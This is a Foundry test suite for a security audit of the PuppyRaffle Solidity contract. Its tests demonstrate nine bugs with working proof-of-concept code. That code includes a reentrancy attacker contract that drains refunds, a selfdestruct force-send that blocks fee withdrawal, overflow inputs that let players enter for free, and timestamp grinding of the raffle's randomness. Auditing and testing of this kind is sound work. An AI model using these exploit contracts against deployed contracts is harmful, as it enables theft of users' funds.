// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

/// @notice Attacker contract that re-enters refund() in its receive() function
contract ReentrancyAttacker {
    PuppyRaffle public target;
    uint256 public index;
    uint256 public callsLeft;

    constructor(PuppyRaffle _target) payable {
        target = _target;
    }

    function attack(uint256 playerIndex, uint256 times) external {
        index = playerIndex;
        callsLeft = times;
        target.refund(playerIndex);
    }

    receive() external payable {
        if (callsLeft > 0) {
            callsLeft--;
            target.refund(index);
        }
    }

    function withdraw() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}

/// @notice Helper contract used to force-send ETH to PuppyRaffle via selfdestruct
contract ForceSender {
    constructor(address payable to) payable {
        selfdestruct(to);
    }
}

contract PuppyRaffleAuditTest is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address playerFour = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(entranceFee, feeAddress, duration);
    }

    /////////////////////////////////////////////////////////
    /// BUG #1: Integer overflow in `entranceFee * length` ///
    /////////////////////////////////////////////////////////
    function testOverflowEnterRafflePaysLess() public {
        uint256 hugeFee = uint256(type(uint256).max) / 2 + 1;
        // Deploy a new raffle with an entrance fee that, when multiplied by 2, overflows to 0
        PuppyRaffle big = new PuppyRaffle(hugeFee, feeAddress, duration);

        address[] memory players = new address[](2);
        players[0] = address(0xA1);
        players[1] = address(0xA2);

        // entranceFee * 2 overflows to 0 in 0.7.6, so msg.value of 0 is accepted
        big.enterRaffle{value: 0}(players);

        assertEq(big.players(0), address(0xA1));
        assertEq(big.players(1), address(0xA2));
        assertEq(address(big).balance, 0);
    }

    ///////////////////////////////////////////////////////////
    /// BUG #2: `selectWinner` has no `onlyOwner` modifier   ///
    ///////////////////////////////////////////////////////////
    function testSelectWinnerIsNotOwnerOnly() public {
        // Anyone can be the caller of selectWinner
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // A non-owner address calls selectWinner — succeeds
        vm.prank(address(0xBADBEEF));
        puppyRaffle.selectWinner();
        // The bug is: selectWinner did not revert when called by a non-owner.
        // We assert that a previous winner was recorded, which means the call succeeded.
        assertTrue(puppyRaffle.previousWinner() != address(0), "Non-owner should be able to call selectWinner");
    }

    ///////////////////////////////////////////////////
    /// BUG #3: Reentrancy in `refund`              ///
    ///////////////////////////////////////////////////
    function testReentrancyRefundDrainsContract() public {
        // Deploy attacker first to know its address, then enter it as a player
        // The attacker will be the 5th player; it re-enters refund() and drains the contract
        ReentrancyAttacker attacker = new ReentrancyAttacker(puppyRaffle);

        address[] memory players = new address[](5);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        players[4] = address(attacker);
        puppyRaffle.enterRaffle{value: entranceFee * 5}(players);

        uint256 idx = puppyRaffle.getActivePlayerIndex(address(attacker));
        uint256 balBefore = address(attacker).balance;
        attacker.attack(idx, 3);

        // Attacker should have drained 4x the entrance fee (1 original + 3 re-entries)
        assertEq(address(attacker).balance - balBefore, entranceFee * 4);
    }

    /////////////////////////////////////////////////////////////
    /// BUG #4: `withdrawFees` DoS via forced ETH (selfdestruct) ///
    /////////////////////////////////////////////////////////////
    function testWithdrawFeesDoSForcedEth() public {
        // Set up a normal round end and withdraw cycle
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Force-send 1 wei into the contract
        new ForceSender{value: 1}(payable(address(puppyRaffle)));

        // Now address(puppyRaffle).balance != totalFees, withdrawFees reverts
        assertEq(address(puppyRaffle).balance, puppyRaffle.totalFees() + 1);
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
    }

    ///////////////////////////////////////////////////
    /// BUG #5: `withdrawFees` DoS via rounding dust ///
    ///////////////////////////////////////////////////
    function testWithdrawFeesDoSRounding() public {
        // Use an entrance fee whose total collected amount (4 players) is not a multiple of 100
        // entranceFee = 1e18 + 25 — times 4 = 4e18 + 100, * 80 / 100 = (4e18+100)*4/5, etc.
        // We can simply use entranceFee = 1 to make the math simpler.
        // 4 * 1 = 4; prizePool = 4*80/100 = 3; fee = 4*20/100 = 0; leftover = 1 wei in contract
        PuppyRaffle r = new PuppyRaffle(1, feeAddress, duration);
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        r.enterRaffle{value: 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        r.selectWinner();

        // 1 wei of dust is left in the contract
        assertEq(address(r).balance, 1);
        // totalFees is 0 but balance is 1, so the equality check fails
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        r.withdrawFees();
    }

    ///////////////////////////////////////////////////
    /// BUG #6: `getActivePlayerIndex` ambiguity     ///
    ///////////////////////////////////////////////////
    function testGetActivePlayerIndexAmbiguity() public {
        address[] memory players = new address[](1);
        players[0] = playerOne;
        puppyRaffle.enterRaffle{value: entranceFee}(players);

        // Both the actual player at index 0 and an unknown address return 0
        assertEq(puppyRaffle.getActivePlayerIndex(playerOne), 0);
        assertEq(puppyRaffle.getActivePlayerIndex(address(0xDEAD)), 0);
    }

    ///////////////////////////////////////////////////
    /// BUG #7: Gas DoS in `enterRaffle` duplicate  ///
    ///////////////////////////////////////////////////
    function testEnterRaffleGasDoS() public {
        // We can demonstrate that the O(n^2) check makes the gas cost
        // grow quadratically by sampling two different array sizes.
        // Note: each `_enterRaffleAndMeasureGas` call uses a fresh contract
        // so the O(n^2) check only depends on the players in that single batch.
        // Doubling the batch size should more than double the gas used.
        uint256 prevGas = _enterRaffleAndMeasureGasFreshContract(50);
        uint256 newGas = _enterRaffleAndMeasureGasFreshContract(100);

        // Gas should grow super-linearly. Doubling the input should
        // more than double the gas used (because of the O(n^2) duplicate check).
        assertGt(newGas, prevGas * 2);
    }

    function _enterRaffleAndMeasureGasFreshContract(uint256 numPlayers) internal returns (uint256 gasUsed) {
        PuppyRaffle r = new PuppyRaffle(entranceFee, feeAddress, duration);
        address[] memory players = new address[](numPlayers);
        for (uint256 i = 0; i < numPlayers; i++) {
            players[i] = address(uint160(0x100000 + i));
        }
        uint256 startGas = gasleft();
        r.enterRaffle{value: entranceFee * numPlayers}(players);
        gasUsed = startGas - gasleft();
    }

    ///////////////////////////////////////////////////
    /// BUG #8: Predictable randomness              ///
    ///////////////////////////////////////////////////
    function testPredictableRandomnessMinerCanControlWinner() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // The miner can roll block.timestamp forward within a small window
        // to shift keccak256(msg.sender, block.timestamp, block.difficulty) % 4
        // and force a particular winnerIndex.
        address target = playerOne;
        uint256 targetIndex = puppyRaffle.getActivePlayerIndex(target);

        // Try a small set of timestamps; the miner can find a winning one
        uint256 playersLength = 4;
        bool found = false;
        for (uint256 dt = 0; dt < 200; dt++) {
            vm.warp(block.timestamp + 1);
            uint256 idx =
                uint256(keccak256(abi.encodePacked(address(this), block.timestamp, block.difficulty)))
                    % playersLength;
            if (idx == targetIndex) {
                found = true;
                break;
            }
        }
        assertTrue(found, "A miner should be able to find a timestamp that picks a chosen player");
    }

    ///////////////////////////////////////////////////
    /// BUG #9: `totalFees` uint64 overflow          ///
    ///////////////////////////////////////////////////
    function testTotalFeesUint64Overflow() public {
        // 4 players each paying 1e18 gives fee = 0.8e18 per round.
        // To overflow uint64 (max ~= 1.84e19) we need ~24 rounds.
        // Use 25 rounds.
        uint256 rounds = 25;
        uint256 singleFee = entranceFee; // 1e18
        uint256 totalRoundsFee = singleFee * 4 * rounds; // 100e18 = 1e20

        vm.deal(address(this), totalRoundsFee);
        for (uint256 r = 0; r < rounds; r++) {
            address[] memory players = new address[](4);
            players[0] = address(uint160(0x1000 + r * 4));
            players[1] = address(uint160(0x1000 + r * 4 + 1));
            players[2] = address(uint160(0x1000 + r * 4 + 2));
            players[3] = address(uint160(0x1000 + r * 4 + 3));
            puppyRaffle.enterRaffle{value: singleFee * 4}(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            puppyRaffle.selectWinner();
        }

        // uint64 max ~= 1.844e19. Actual accumulated fee = 0.8e18 * 25 = 2e19 > uint64 max
        // So totalFees has silently overflowed. We can detect this by checking
        // the type(uint64).max boundary has been crossed.
        uint256 realFees = (totalRoundsFee * 20) / 100; // 2e19
        uint256 storedFees = uint256(puppyRaffle.totalFees());
        assertGt(realFees, type(uint64).max, "Real fees should exceed uint64 max");
        assertLt(storedFees, realFees, "Stored totalFees wrapped around due to overflow");
    }
}
